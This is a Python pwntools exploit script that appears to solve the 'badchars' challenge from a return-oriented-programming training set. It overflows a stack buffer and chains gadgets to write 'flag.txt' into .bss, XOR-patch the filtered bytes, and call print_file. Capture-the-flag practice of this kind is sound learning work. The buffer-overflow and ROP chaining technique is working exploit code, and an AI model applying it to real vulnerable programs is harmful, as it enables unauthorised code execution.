from pwn import *

binary = './badchars'
elf= context.binary = ELF(binary)
context.log_level = "debug"



POP_RDI= 0x00000000004006a3 # pop rdi ; ret
RET= 0x00000000004004ee # ret
MOV = 0x0000000000400634 # mov qword ptr [r13], r12 ; ret
POP = 0x000000000040069c # pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
bss =  0x0000000000601038  # bss ofsset 
POP_r14_r15 = 0x00000000004006a0 # pop r14 ; pop r15 ; ret
POP_r15 = 0x00000000004006a2 # pop r15 ; ret
XOR = 0x0000000000400628 # xor byte ptr [r15], r14b ; ret
main = elf.symbols['main']
flag = b"flag.txt"
bad = 0xeb
block = ['a', 'x' , 'g', '.']
def init(block):
   keys = {}
   for k in block:
    keys[k]=ord(k)^bad
   print(keys)
   return keys

def fixing_bad_char(ch, location, block  , keys, p):

    pos= location
    
    for i in range(len(ch)):
        for j in range(len(block)):
            if ch[i]==block[j]:
               p.recvuntil(b"> ")
               payload=flat(
                b'A'*40,
                POP_r14_r15,
                keys[block[j]] ,
                pos ,
                XOR ,
                main
               )
               p.sendline(payload)
        pos+=1       

write_payload = flat(
    b"A"*40,
    POP, 
    flag,
    bss,
    0,
    0,
    MOV,
    main
)


exec_payload = flat(
    b"A"*40,
    POP_RDI,
    bss ,
    elf.plt['print_file']
)        

p = process()

p.recvuntil(b"> ")
p.sendline(write_payload)

ch= "flag.txt"
keys = init(block)
fixing_bad_char(ch, bss, block ,keys , p)


p.recvuntil(b"> ")
p.sendline(exec_payload)

p.interactive()